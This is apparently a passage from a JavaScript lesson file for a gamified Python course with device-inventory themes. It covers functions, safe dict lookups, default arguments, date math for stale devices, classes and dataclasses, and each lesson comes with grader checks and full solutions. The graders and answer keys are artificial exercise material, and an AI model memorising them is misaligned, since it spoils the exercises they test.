    pitfalls: [
      `Forgetting <code>return</code> — the function then yields <code>None</code>, a common "why is my result empty?" bug.`,
      `Confusing printing with returning; a function that only prints can't be composed/tested.`,
      `Overly long functions — if it does five things, split it.`,
    ],
    why: `Functions are the unit of reuse and testing. Interviewers expect you to factor repeated logic into a named function with a clear signature and return value.`,
    keyPoints: [
      "def name(params): … return value.",
      "No return → returns None; inner variables are local.",
      "One job per function; return (don't just print) results.",
    ],
    references: [
      { title: "Python Tutorial — Defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
      { title: "PEP 257 — Docstring conventions", url: "https://peps.python.org/pep-0257/" },
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
    ],
    concept: `<pre>def make_tag(os_name):
    return os_name.lower()

make_tag("Windows")   # "windows"</pre>`,
    task: `Write <code>device_label(name, os_name)</code> that returns the name UPPER-cased and the OS lower-cased joined by a slash — e.g. <code>device_label("laptop-01", "Windows")</code> → <code>"LAPTOP-01/windows"</code>.`,
    starter: `# define device_label(name, os_name)\n`,
    check: `
if 'device_label' not in globals() or not callable(device_label):
    _feedback = "Define def device_label(name, os_name):"
elif device_label("laptop-01", "Windows")=="LAPTOP-01/windows" and device_label("MAC-02", "macOS")=="MAC-02/macos":
    _passed = True; _feedback = "One tool, two inputs, a clean normalized label. 🔧"
else:
    _feedback = "Return an f-string: name.upper(), a slash, then os_name.lower()."
`,
    hints: ['Define def device_label(name, os_name): then return a value.', 'Normalize each part: .upper() on the name, .lower() on the OS.', 'Join the two normalized parts with a slash inside one returned f-string.'],
    solution: `def device_label(name, os_name):\n    return f"{name.upper()}/{os_name.lower()}"\n\nprint(device_label("laptop-01", "Windows"))`,
  },
  {
    id: "l17", world: "w4", title: "The Tag Factory", xp: 90,
    story: `A function that returns a whole <b>list</b> of tags for a device.`,
    deepDive: `Functions can build and return any structure — a list, dict, tuple, or another object. Build it up locally, then return it:
<pre>def get_tags(device):
    tags = [device["os"].lower()]
    tags.append("compliant" if device["compliant"] else "non-compliant")
    return tags</pre>
<p>Returning a <i>value</i> (not printing) lets callers chain and combine results: <code>all_tags = get_tags(a) + get_tags(b)</code>. This is the seed of a real tag engine.</p>`,
    examples: [
      `<b>Return a dict:</b> <code>return {"name": d["name"], "tags": tags}</code> — a structured record per device.`,
      `<b>Compose:</b> <code>tag_map = {d["id"]: get_tags(d) for d in devices}</code> builds the whole map by calling the function per device.`,
    ],
    pitfalls: [
      `Building a list but forgetting to <code>return</code> it (returns None).`,
      `Returning a reference to a shared/mutable object the caller might change — return a fresh list per call.`,
      `Doing the printing inside instead of returning — breaks reuse in the map/comprehension above.`,
    ],
    why: `"Write a function that returns tags/alerts/findings for an item" is the shape of countless interview tasks and real tooling. Returning clean structures is what makes code composable.`,
    keyPoints: [
      "Functions can return lists/dicts/any object.",
      "Build locally, return the whole structure.",
      "Returning values (not printing) enables composition.",
    ],
    references: [
      { title: "Python Tutorial — More on defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#more-on-defining-functions" },
      { title: "Python docs — return statement", url: "https://docs.python.org/3/reference/simple_stmts.html#the-return-statement" },
      { title: "Python docs — defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
    ],
    concept: `<pre>def get_tags(device):
    tags = [device["os"].lower()]
    tags.append("compliant" if device["compliant"] else "non-compliant")
    return tags</pre>
<code>A if cond else B</code> is a one-line choice.`,
    task: `Write <code>get_tags(device)</code> returning [OS lowercased, then "compliant" or "non-compliant"].`,
    starter: `# define get_tags(device)\n`,
    check: `
if 'get_tags' not in globals() or not callable(get_tags):
    _feedback = "Define def get_tags(device):"
else:
    _a = get_tags({"os":"Windows","compliant":True})
    _b = get_tags({"os":"macOS","compliant":False})
    if sorted(_a)==sorted(["windows","compliant"]) and sorted(_b)==sorted(["macos","non-compliant"]):
        _passed = True; _feedback = "The core of a tag engine, in a function. 🏭"
    else:
        _feedback = f"Compliant Windows should give ['windows','compliant']; got {_a}."
`,
    hints: ['Start tags = [device["os"].lower()]', 'tags.append("compliant" if device["compliant"] else "non-compliant")', 'return tags'],
    solution: `def get_tags(device):\n    tags = [device["os"].lower()]\n    tags.append("compliant" if device["compliant"] else "non-compliant")\n    return tags\n\nprint(get_tags({"os":"Windows","compliant":True}))`,
  },
  {
    id: "l18", world: "w4", title: "Safe Lookups", xp: 80,
    story: `A missing key crashes a script. <code>.get()</code> gives a fallback instead.`,
    deepDive: `Real API records are inconsistent — fields come and go. <code>dict.get</code> reads a key without risking a crash:
<pre>device.get("owner")               # None if missing
device.get("owner", "unassigned") # custom default
# vs
device["owner"]                   # KeyError if missing!</pre>
<p>Related safe-access tools: <code>dict.setdefault(k, default)</code> (read-or-create), and for nested data, guard each level or use <code>.get(...)</code> chains with defaults.</p>`,
    examples: [
      `<b>Default value:</b> <code>get_owner = lambda d: d.get("owner", "unassigned")</code> never throws.`,
      `<b>Nested safe read:</b> <code>data.get("user", {}).get("email")</code> — won't crash even if <code>user</code> is absent.`,
    ],
    pitfalls: [
      `Using <code>[]</code> on fields that may be missing is the top cause of crashes on real data — reserve <code>[]</code> for keys you <i>know</i> exist.`,
      `<code>.get()</code> returning <code>None</code> can surprise later code — supply a sensible default (<code>""</code>, <code>[]</code>, <code>"unassigned"</code>).`,
      `<code>.get()</code> only guards one level; nested access needs a default at each step.`,
    ],
    why: `Defensive reads are the difference between a script that survives messy production data and one that dies on row 3. "How do you handle a possibly-missing field?" is a frequent practical question.`,
    keyPoints: [
      "dict.get(key[, default]) reads without KeyError.",
      "[] is for keys you're certain exist; .get for uncertain ones.",
      "Chain .get with {} defaults for nested data.",
    ],
    references: [
      { title: "Python docs — dict.get", url: "https://docs.python.org/3/library/stdtypes.html#dict.get" },
      { title: "Python docs — dict.setdefault", url: "https://docs.python.org/3/library/stdtypes.html#dict.setdefault" },
      { title: "Python docs — defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
    ],
    concept: `<pre>device.get("owner")               # None if missing
device.get("owner", "unassigned") # fallback</pre>`,
    task: `Write <code>describe(device)</code> returning <code>f"{owner} / {os_name}"</code>, where <code>owner</code> falls back to <code>"unassigned"</code> and <code>os_name</code> falls back to <code>"unknown"</code> when those keys are missing.`,
    starter: `# define describe(device)\n`,
    check: `
if 'describe' not in globals() or not callable(describe):
    _feedback = "Define def describe(device):"
elif (describe({"owner": "alice", "os": "Windows"})=="alice / Windows"
      and describe({"name": "PC-1"})=="unassigned / unknown"
      and describe({"os": "iOS"})=="unassigned / iOS"):
    _passed = True; _feedback = "Crash-proof lookups — missing fields fall back instead of exploding. 🛡️"
else:
    _feedback = 'Use device.get("owner", "unassigned") and device.get("os", "unknown"), then combine them.'
`,
    hints: ['.get(key, default) returns the default instead of raising when a key is absent.', 'Read both owner and os, each with its own fallback value.', 'Combine the two safely-read values into one returned f-string — never use [] on fields that might be missing.'],
    solution: `def describe(device):\n    owner = device.get("owner", "unassigned")\n    os_name = device.get("os", "unknown")\n    return f"{owner} / {os_name}"\n\nprint(describe({"name": "PC-1"}))`,
  },
  {
    id: "l19", world: "w4", title: "Default Arguments", xp: 90,
    story: `Functions can take optional inputs with defaults — flexible, reusable tools.`,
    deepDive: `Parameters can have <b>default values</b>, making them optional. Callers can also pass arguments <b>by keyword</b> for clarity:
<pre>def tag_device(device, prefix="auto"):
    return f"{prefix}:{device['os'].lower()}"

tag_device(d)                 # uses default -> "auto:windows"
tag_device(d, "manual")       # positional
tag_device(d, prefix="scan")  # keyword (clearest)</pre>
<p><code>*args</code> captures extra positional arguments, <code>**kwargs</code> extra keyword ones — useful for flexible wrappers and decorators.</p>`,
    examples: [
      `<b>Keyword call:</b> <code>connect(host, port=443, verify=True)</code> reads far clearer than <code>connect(host, 443, True)</code>.`,
      `<b>Flexible wrapper:</b> <code>def log(*args, **kwargs): ...</code> accepts any arguments and forwards them.`,
    ],
    pitfalls: [
      `<b>Mutable default trap:</b> <code>def f(x, acc=[])</code> — the same list is reused across calls and accumulates! Use <code>acc=None</code> then <code>acc = acc or []</code> inside.`,
      `Default arguments are evaluated once at definition time, not per call (the cause of the trap above).`,
      `Required (non-default) parameters must come before defaulted ones in the signature.`,
    ],
    why: `Defaults and keyword args make APIs ergonomic. The mutable-default-argument gotcha is a <b>classic interview question</b> — knowing it (and the <code>None</code> fix) stands out.`,
    keyPoints: [
      "Defaults make parameters optional: def f(x, p='auto').",
      "Call by keyword for clarity; *args/**kwargs for flexibility.",
      "Never use a mutable default ([]/{}) — use None and create inside.",
    ],
    references: [
      { title: "Python Tutorial — Default argument values", url: "https://docs.python.org/3/tutorial/controlflow.html#default-argument-values" },
      { title: "Python Tutorial — Keyword arguments", url: "https://docs.python.org/3/tutorial/controlflow.html#keyword-arguments" },
      { title: "Python docs — defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
    ],
    concept: `<pre>def label(device, prefix="auto"):
    return f"{prefix}:{device['os'].lower()}"

label(d)              # "auto:windows"
label(d, "manual")    # "manual:windows"</pre>`,
    task: `Write <code>tag_device(device, prefix="auto")</code> returning <code>f"{prefix}:{os lowercased}"</code>.`,
    starter: `# define tag_device(device, prefix="auto")\n`,
    check: `
if 'tag_device' not in globals() or not callable(tag_device):
    _feedback = "Define def tag_device(device, prefix='auto'):"
else:
    _a = tag_device({"os":"Windows"})
    _b = tag_device({"os":"iOS"}, "manual")
    if _a=="auto:windows" and _b=="manual:ios":
        _passed = True; _feedback = "Optional args = flexible tools. 🎛️"
    else:
        _feedback = f"Expected 'auto:windows' and 'manual:ios'; got '{_a}' and '{_b}'."
`,
    hints: [
      'Default goes in the signature: prefix="auto"',
      "Return an f-string: f\"{prefix}:{device['os'].lower()}\"",
      'Give prefix its default in the signature, then return an f-string that drops in the prefix and the lower-cased OS.',
    ],
    solution: `def tag_device(device, prefix="auto"):\n    return f"{prefix}:{device['os'].lower()}"\n\nprint(tag_device({"os":"Windows"}))\nprint(tag_device({"os":"iOS"}, "manual"))`,
  },
  {
    id: "l20", world: "w4", title: "Days Since Last Seen", xp: 100,
    story: `Finding stale devices needs date math. Python's <code>datetime</code> handles it.`,
    deepDive: `The <code>datetime</code> module models dates and times. Subtracting two dates gives a <code>timedelta</code>, whose <code>.days</code> is the gap:
<pre>from datetime import date, datetime, timedelta
d1 = date(2026, 9, 15)
d2 = date(2026, 11, 13)
(d2 - d1).days                 # 59

datetime.strptime("2026-09-15", "%Y-%m-%d")   # text -> datetime (parse)
some_dt.strftime("%Y-%m-%d")                    # datetime -> text (format)
date.today() - timedelta(days=30)               # "30 days ago"</pre>
<p><code>strptime</code> <b>p</b>arses a string; <code>strftime</code> <b>f</b>ormats one. Format codes: <code>%Y</code> year, <code>%m</code> month, <code>%d</code> day, <code>%H:%M:%S</code> time.</p>`,
    examples: [
      `<b>Days since last seen:</b> <code>(NOW - datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()).days</code> → flag if > 30.`,
      `<b>Cutoff:</b> <code>cutoff = date.today() - timedelta(days=90)</code>, then compare <code>last_login < cutoff</code>.`,
    ],
    pitfalls: [
      `Wrong format string in <code>strptime</code> raises ValueError — the code must match the text exactly (dashes, zero-padding).`,
      `<b>Naive vs aware:</b> a datetime without a timezone is "naive"; comparing naive and timezone-aware datetimes errors. Be consistent (prefer UTC for logs).`,
      `Comparing a <code>date</code> with a <code>datetime</code> directly fails — convert with <code>.date()</code> first.`,
    ],
    why: `Stale-account detection, retention windows, token expiry, and log timelines are all date math. <code>strptime</code>/<code>timedelta</code> fluency shows you can handle real time-series security data.`,
    keyPoints: [
      "date2 - date1 → timedelta; .days is the gap.",
      "strptime parses text→datetime; strftime formats datetime→text.",
      "Mind naive vs timezone-aware datetimes (use UTC for logs).",
    ],
    references: [
      { title: "Python docs — datetime module", url: "https://docs.python.org/3/library/datetime.html" },
      { title: "strftime/strptime format codes", url: "https://docs.python.org/3/library/datetime.html#strftime-and-strptime-format-codes" },
      { title: "Python docs — defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
    ],
    concept: `<pre>from datetime import date
last = date(2026, 9, 15)
today = date(2026, 11, 13)
gap = (today - last).days    # 59</pre>
Subtracting dates gives a timedelta; <code>.days</code> is the number of days.`,
    task: `Given <code>today</code> and a list of <code>devices</code> each with a <code>last_seen</code> date, build <code>stale</code> — the sorted names of devices last seen more than 30 days ago — and set <code>max_gap</code> to the largest days-since value across the fleet.`,
    starter: `from datetime import date\ntoday = date(2026, 11, 13)\ndevices = [\n    {"name": "LAPTOP-01", "last_seen": date(2026, 11, 10)},\n    {"name": "PHONE-07",  "last_seen": date(2026, 9, 1)},\n    {"name": "SERVER-09", "last_seen": date(2026, 10, 1)},\n]\n\n# stale = ?   max_gap = ?\n`,
    check: `
_exp = ["PHONE-07", "SERVER-09"]
if 'stale' not in globals() or 'max_gap' not in globals():
    _feedback = "Create both stale and max_gap."
elif sorted(stale) == _exp and max_gap == 73:
    _passed = True; _feedback = "Date math across the fleet — stale devices found, worst gap flagged. 📅"
else:
    _feedback = f"Expected stale={_exp} and max_gap=73. Got {globals().get('stale')} / {globals().get('max_gap')}."
`,
    hints: ['Subtracting two dates gives a timedelta; its .days is the gap in days.', 'Loop the devices, compute each gap, and collect names where the gap passes 30.', 'Track the biggest gap separately — max() over every device gap gives max_gap.'],
    solution: `from datetime import date\ntoday = date(2026, 11, 13)\ndevices = [\n    {"name": "LAPTOP-01", "last_seen": date(2026, 11, 10)},\n    {"name": "PHONE-07",  "last_seen": date(2026, 9, 1)},\n    {"name": "SERVER-09", "last_seen": date(2026, 10, 1)},\n]\n\nstale = []\ngaps = []\nfor d in devices:\n    gap = (today - d["last_seen"]).days\n    gaps.append(gap)\n    if gap > 30:\n        stale.append(d["name"])\nstale = sorted(stale)\nmax_gap = max(gaps)\nprint(stale, max_gap)`,
  },

  {
    id: "c4", world: "w4", title: "Capstone: Stale Device Hunter", xp: 160,
    story: `No hints. Package date logic into reusable functions, then use them to hunt stale devices.`,
    deepDive: `Factor the calculation into a small, testable function (<code>days_since</code>) and build the higher-level tool (<code>flag_stale</code>) on top. Small functions compose into real tools.`,
    why: `Interviewers want functions, not one long script. A clean helper plus a function that uses it shows you decompose problems.`,
    keyPoints: ["(today - d).days gives whole days between dates.", "Build flag_stale on top of days_since.", "Return sorted results for stable output."],
    references: [
      { title: "Python docs — datetime", url: "https://docs.python.org/3/library/datetime.html" },
      { title: "Python docs — defining functions", url: "https://docs.python.org/3/tutorial/controlflow.html#defining-functions" },
    ],
    concept: `Write <code>days_since(d, today)</code> and <code>flag_stale(devices, today, threshold)</code>, then call it.`,
    task: `Define <code>days_since(d, today)</code> returning whole days between two dates, and <code>flag_stale(devices, today, threshold)</code> returning the sorted names whose <code>last_seen</code> is more than <code>threshold</code> days before <code>today</code>. Set <code>stale</code> = the result for the given data.`,
    starter: `from datetime import date\ntoday = date(2026, 11, 13)\nthreshold = 60\ndevices = [\n    {"name": "A", "last_seen": date(2026, 11, 10)},\n    {"name": "B", "last_seen": date(2026, 8, 1)},\n    {"name": "C", "last_seen": date(2026, 10, 1)},\n]\n\n# define days_since, flag_stale; set stale = flag_stale(devices, today, threshold)\n`,
    check: `
if 'stale' not in globals():
    _feedback = "Create stale via flag_stale."
elif list(stale) == ["B"]:
    _passed = True; _feedback = "🏆 Reusable functions composed into a working hunter."
else:
    _feedback = f"Expected ['B'] (only B is >60 days old). Got {list(globals().get('stale', []))}."
`,
    hints: [],
    solution: `from datetime import date\ntoday = date(2026, 11, 13)\nthreshold = 60\ndevices = [\n    {"name": "A", "last_seen": date(2026, 11, 10)},\n    {"name": "B", "last_seen": date(2026, 8, 1)},\n    {"name": "C", "last_seen": date(2026, 10, 1)},\n]\n\ndef days_since(d, today):\n    return (today - d).days\n\ndef flag_stale(devices, today, threshold):\n    return sorted(dev["name"] for dev in devices if days_since(dev["last_seen"], today) > threshold)\n\nstale = flag_stale(devices, today, threshold)\nprint(stale)`,
  },

  /* ================= WORLD 25: CLASSES & OBJECTS ================= */
  {
    id: "o1", world: "w25", title: "Your First Class", xp: 80,
    story: `A class bundles <b>data</b> and the <b>behavior</b> that acts on it into one object — exactly how SDKs model a device, a client, or a session.`,
    deepDive: `A <code>class</code> is a blueprint; an instance is one object built from it. <code>__init__</code> runs when you create an instance and sets up its state; <code>self</code> is that instance; methods are functions that act on it:
<pre>class Device:
    def __init__(self, name, os):
        self.name = name      # per-instance state
        self.os = os
        self.tags = []
    def add_tag(self, tag):   # behavior
        if tag not in self.tags:
            self.tags.append(tag)

d = Device("LAPTOP-01", "Windows")
d.add_tag("compliant")</pre>
<p>Each instance has its <i>own</i> state — two Devices don't share <code>tags</code>.</p>`,
    why: `You consume classes constantly (every SDK client is one). Being able to define one — state in <code>__init__</code>, behavior in methods — is baseline "can you model a thing in Python?".`,
    keyPoints: [
      "class = blueprint; instance = one object built from it.",
      "__init__ sets per-instance state; self is the instance.",
      "Methods are functions that take self and act on the object.",
    ],
    references: [
      { title: "Python docs — Classes", url: "https://docs.python.org/3/tutorial/classes.html" },
      { title: "Real Python — OOP in Python", url: "https://realpython.com/python3-object-oriented-programming/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>class Device:
    def __init__(self, name, os):
        self.name = name; self.os = os; self.tags = []
    def add_tag(self, tag):
        if tag not in self.tags: self.tags.append(tag)</pre>`,
    task: `Define a class <code>Device</code> with <code>__init__(self, name, os)</code> that stores <code>name</code>, <code>os</code>, and an empty <code>tags</code> list, and a method <code>add_tag(self, tag)</code> that appends a tag only if it's not already there. Create <code>d = Device("LAPTOP-01", "Windows")</code>, add <code>"compliant"</code> twice, then set <code>dname = d.name</code> and <code>result = d.tags</code>.`,
    starter: `# define class Device with __init__ and add_tag\n# d = Device("LAPTOP-01", "Windows"); add "compliant" twice\n# dname = ? ; result = ?\n`,
    check: `
if 'dname' not in globals() or 'result' not in globals():
    _feedback = "Create d, then dname and result."
elif dname == "LAPTOP-01" and result == ["compliant"]:
    _passed = True; _feedback = "🏗️ A real object: state in __init__, behavior in a method, and no duplicate tag. That's a class."
else:
    _feedback = f"Expected dname 'LAPTOP-01' and result ['compliant'] (deduped). Got dname={globals().get('dname')!r}, result={globals().get('result')!r}."
`,
    hints: ["Store state in __init__: self.name, self.os, self.tags = [].", "add_tag should check 'if tag not in self.tags' before appending.", "Adding 'compliant' twice must still leave just one."],
    solution: `class Device:\n    def __init__(self, name, os):\n        self.name = name\n        self.os = os\n        self.tags = []\n    def add_tag(self, tag):\n        if tag not in self.tags:\n            self.tags.append(tag)\n\nd = Device("LAPTOP-01", "Windows")\nd.add_tag("compliant")\nd.add_tag("compliant")\ndname = d.name\nresult = d.tags\nprint(dname, result)`,
  },
  {
    id: "o2", world: "w25", title: "Properties & repr", xp: 90,
    story: `Objects should expose clean derived values and print readably — <code>@property</code> and <code>__repr__</code> do that.`,
    deepDive: `A <code>@property</code> turns a method into a computed attribute you access without parentheses; <code>__repr__</code> gives a useful string for debugging and logs:
<pre>class Device:
    def __init__(self, name, compliant):
        self.name = name; self.compliant = compliant
    @property
    def status(self):
        return "ok" if self.compliant else "review"
    def __repr__(self):
        return f"Device({self.name}, {self.status})"</pre>
<p><code>d.status</code> (no parens) reads like data but is computed live. A good <code>__repr__</code> makes objects legible in logs and the REPL.</p>`,
    why: `Clean objects matter in reviews: a computed property avoids stale duplicate state, and a real __repr__ saves you in debugging. Both are quick wins interviewers notice.`,
    keyPoints: [
      "@property = computed attribute, accessed without ().",
      "__repr__ = the object's debug/log string.",
      "Compute derived values; don't store what you can derive.",
    ],
    references: [
      { title: "Python docs — property", url: "https://docs.python.org/3/library/functions.html#property" },
      { title: "Python docs — classes", url: "https://docs.python.org/3/tutorial/classes.html" },
      { title: "Real Python — OOP in Python", url: "https://realpython.com/python3-object-oriented-programming/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>@property
def status(self):
    return "ok" if self.compliant else "review"
def __repr__(self):
    return f"Device({self.name}, {self.status})"</pre>`,
    task: `Define <code>Device</code> with <code>__init__(self, name, compliant)</code>, a <code>@property</code> <code>status</code> returning <code>"ok"</code> if compliant else <code>"review"</code>, and <code>__repr__</code> returning <code>f"Device({name}, {status})"</code>. Create <code>d = Device("SRV-1", False)</code>; set <code>st = d.status</code> and <code>rep = repr(d)</code>.`,
    starter: `# define Device with a status property and __repr__\n# d = Device("SRV-1", False) ; st = ? ; rep = ?\n`,
    check: `
if 'st' not in globals() or 'rep' not in globals():
    _feedback = "Create st and rep."
elif st == "review" and rep == "Device(SRV-1, review)":
    _passed = True; _feedback = "🏷️ status reads like an attribute but is computed, and repr is log-ready. Clean object."
else:
    _feedback = f"Expected st 'review' and rep 'Device(SRV-1, review)'. Got st={globals().get('st')!r}, rep={globals().get('rep')!r}."
`,
    hints: ["Decorate the method with @property; access it as d.status (no parens).", "__repr__ should return f\"Device({self.name}, {self.status})\".", "repr(d) calls __repr__."],
    solution: `class Device:\n    def __init__(self, name, compliant):\n        self.name = name\n        self.compliant = compliant\n    @property\n    def status(self):\n        return "ok" if self.compliant else "review"\n    def __repr__(self):\n        return f"Device({self.name}, {self.status})"\n\nd = Device("SRV-1", False)\nst = d.status\nrep = repr(d)\nprint(st, rep)`,
  },
  {
    id: "o3", world: "w25", title: "Inheritance, Used Well", xp: 100,
    story: `When several things share behavior, a base class holds the common part and subclasses specialize — but keep it shallow.`,
    deepDive: `A subclass reuses and overrides a base class; <code>super().__init__(...)</code> calls the parent's setup:
<pre>class Resource:
    def __init__(self, id):
        self.id = id
    def audit(self):
        return []                 # base: nothing to flag

class Device(Resource):
    def __init__(self, id, compliant):
        super().__init__(id)
        self.compliant = compliant
    def audit(self):              # override
        return [] if self.compliant else ["non-compliant"]</pre>
<p><b>Use sparingly.</b> Inheritance models a true "is-a" relationship. For "has-a", prefer <b>composition</b> (hold an object as an attribute) and keep hierarchies one level deep — deep trees get brittle.</p>`,
    why: `Interviews probe whether you reach for inheritance thoughtfully. Knowing super(), override, isinstance — and that composition is often better — signals maturity, not just syntax.`,
    keyPoints: [
      "Subclass reuses + overrides a base; super() calls the parent.",
      "isinstance(obj, Base) is True for subclasses.",
      "Prefer composition over deep inheritance; keep it shallow.",
    ],
    references: [
      { title: "Python docs — Inheritance", url: "https://docs.python.org/3/tutorial/classes.html#inheritance" },
      { title: "Python docs — classes", url: "https://docs.python.org/3/tutorial/classes.html" },
      { title: "Real Python — OOP in Python", url: "https://realpython.com/python3-object-oriented-programming/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>class Device(Resource):
    def __init__(self, id, compliant, days):
        super().__init__(id); self.compliant = compliant; self.days = days
    def audit(self): ...   # override the base</pre>`,
    task: `Make a base <code>Resource</code> with <code>__init__(self, id)</code> and <code>audit(self)</code> returning <code>[]</code>. Make <code>Device(Resource)</code> taking <code>(id, compliant, days_since_seen)</code> (call <code>super().__init__</code>) whose <code>audit</code> returns issues: <code>"non-compliant"</code> if not compliant, <code>"stale"</code> if <code>days_since_seen &gt; 30</code>. Create <code>Device("DEV-9", False, 45)</code>; set <code>issues = sorted(d.audit())</code> and <code>is_resource = isinstance(d, Resource)</code>.`,
    starter: `# class Resource (base) and class Device(Resource) overriding audit\n# d = Device("DEV-9", False, 45) ; issues = sorted(d.audit()) ; is_resource = ?\n`,
    check: `
if 'issues' not in globals() or 'is_resource' not in globals():
    _feedback = "Create issues and is_resource."
elif issues == ["non-compliant", "stale"] and is_resource is True:
    _passed = True; _feedback = "🧬 Shared behavior in the base, specialised in the subclass, and isinstance proves the 'is-a'. Inheritance used well."
else:
    _feedback = f"Expected issues ['non-compliant', 'stale'] and is_resource True. Got issues={globals().get('issues')!r}, is_resource={globals().get('is_resource')!r}."
`,
    hints: ["Device.__init__ should call super().__init__(id) then store its own fields.", "audit builds a list: add 'non-compliant' if not compliant, 'stale' if days_since_seen > 30.", "isinstance(d, Resource) is True because Device subclasses Resource."],
    solution: `class Resource:\n    def __init__(self, id):\n        self.id = id\n    def audit(self):\n        return []\n\nclass Device(Resource):\n    def __init__(self, id, compliant, days_since_seen):\n        super().__init__(id)\n        self.compliant = compliant\n        self.days_since_seen = days_since_seen\n    def audit(self):\n        issues = []\n        if not self.compliant:\n            issues.append("non-compliant")\n        if self.days_since_seen > 30:\n            issues.append("stale")\n        return issues\n\nd = Device("DEV-9", False, 45)\nissues = sorted(d.audit())\nis_resource = isinstance(d, Resource)\nprint(issues, is_resource)`,
  },
  {
    id: "o4", world: "w25", title: "Class vs dict vs dataclass", xp: 100,
    story: `The interview question: "would you use a dict, a class, or a dataclass here?" Knowing the trade-off is the real skill.`,
    deepDive: `Three ways to hold structured data, each with a fit:
<ul>
<li><b>dict</b> — loose, dynamic keys. Best for unknown/arbitrary shapes and JSON you just parsed.</li>
<li><b>class</b> — when the thing has real <i>behavior</i> or invariants to enforce.</li>
<li><b>dataclass</b> — a class that's mostly data: you get <code>__init__</code>, <code>__repr__</code> and <code>__eq__</code> for free. The sweet spot for known-shape records.</li>
</ul>
<pre>from dataclasses import dataclass
@dataclass
class Finding:
    severity: str
    host: str
    score: int = 0

Finding("high","h1") == Finding("high","h1")   # True — free __eq__</pre>`,
    why: `Reaching for a dataclass for a record (not a bare dict, not a hand-written class) is exactly the judgment reviewers and interviewers look for.`,
    keyPoints: [
      "dict for arbitrary/JSON shapes; class for behavior/invariants.",
      "dataclass = known-shape record with free init/repr/eq.",
      "Pick the lightest tool that still gives the guarantees you need.",
    ],
    references: [
      { title: "Python docs — dataclasses", url: "https://docs.python.org/3/library/dataclasses.html" },
      { title: "Python docs — classes", url: "https://docs.python.org/3/tutorial/classes.html" },
      { title: "Real Python — OOP in Python", url: "https://realpython.com/python3-object-oriented-programming/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>@dataclass
class Finding:
    severity: str
    host: str
    score: int = 0</pre>`,
    task: `Define a <code>@dataclass</code> <code>Finding</code> with fields <code>severity: str</code>, <code>host: str</code>, and <code>score: int = 0</code>. Create <code>f = Finding("high", "h1", 5)</code>; set <code>auto_repr = repr(f)</code> and <code>eq = (Finding("high", "h1") == Finding("high", "h1"))</code>.`,
    starter: `from dataclasses import dataclass\n\n# @dataclass Finding(severity, host, score=0)\n# f = Finding("high", "h1", 5) ; auto_repr = repr(f) ; eq = ?\n`,
    check: `
if 'auto_repr' not in globals() or 'eq' not in globals():
    _feedback = "Create auto_repr and eq."
elif eq is True and "Finding(" in auto_repr and "severity='high'" in auto_repr:
    _passed = True; _feedback = "🎯 A dataclass gave you a clean repr AND value equality for free — the right tool for a record."
else:
    _feedback = f"Expected eq True and a dataclass repr containing severity='high'. Got eq={globals().get('eq')!r}, auto_repr={globals().get('auto_repr')!r}."
`,
    hints: ["Decorate with @dataclass and annotate the fields with types.", "score: int = 0 gives a default.", "Two dataclass instances with equal fields compare == automatically."],
    solution: `from dataclasses import dataclass\n\n@dataclass\nclass Finding:\n    severity: str\n    host: str\n    score: int = 0\n\nf = Finding("high", "h1", 5)\nauto_repr = repr(f)\neq = Finding("high", "h1") == Finding("high", "h1")\nprint(auto_repr, eq)`,
  },
  {
    id: "o5", world: "w25", title: "Capstone: Build a TagManager", xp: 180,
    story: `No hints. Build a small stateful manager class — the shape of a real automation client that holds an inventory and acts on it.`,
    deepDive: `This mirrors how you'd wrap a device inventory (or an API client): state in <code>__init__</code>, methods that mutate or report on it. Compose; keep methods focused.`,
    why: `A class that holds state and exposes clear methods is exactly how you'd structure reusable automation — and a clean, tested small class is a strong interview artifact.`,
    keyPoints: [
      "Hold the collection as instance state.",
      "Methods mutate state (tag) and derive views (report).",
      "Return useful values so callers can act/verify.",
    ],
    references: [
      { title: "Python docs — Classes", url: "https://docs.python.org/3/tutorial/classes.html" },
      { title: "Real Python — OOP in Python", url: "https://realpython.com/python3-object-oriented-programming/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `Build a <code>TagManager</code> holding device dicts, with <code>add</code>, <code>tag_noncompliant</code>, and <code>report</code> methods.`,
    task: `Write a class <code>TagManager</code>: <code>__init__</code> starts an empty <code>devices</code> list; <code>add(device)</code> appends a device dict; <code>tag_noncompliant()</code> appends <code>"quarantine"</code> to the <code>tags</code> list of every device whose <code>compliant</code> is False (create the list if missing) and returns how many it tagged; <code>report()</code> returns a dict of <code>os</code> → count. Then build the manager with the three given devices and set <code>quarantined</code> = <code>tag_noncompliant()</code> result and <code>rep</code> = <code>report()</code>.`,
    starter: `# class TagManager with __init__, add, tag_noncompliant, report\n# tm = TagManager(); add these three, then set quarantined and rep:\n#   {"name":"A","os":"Windows","compliant":True}\n#   {"name":"B","os":"Windows","compliant":False}\n#   {"name":"C","os":"macOS","compliant":False}\n`,
    check: `
if 'quarantined' not in globals() or 'rep' not in globals():
    _feedback = "Create the TagManager, then quarantined and rep."
elif quarantined == 2 and rep == {"Windows": 2, "macOS": 1} and tm.devices[1].get("tags") == ["quarantine"]:
    _passed = True; _feedback = "🏆 A stateful manager class — holds an inventory, mutates it, and reports on it. That's how real automation is structured."
else:
    _feedback = f"Expected quarantined 2 and rep {{'Windows': 2, 'macOS': 1}} with B tagged. Got quarantined={globals().get('quarantined')!r}, rep={globals().get('rep')!r}."
`,
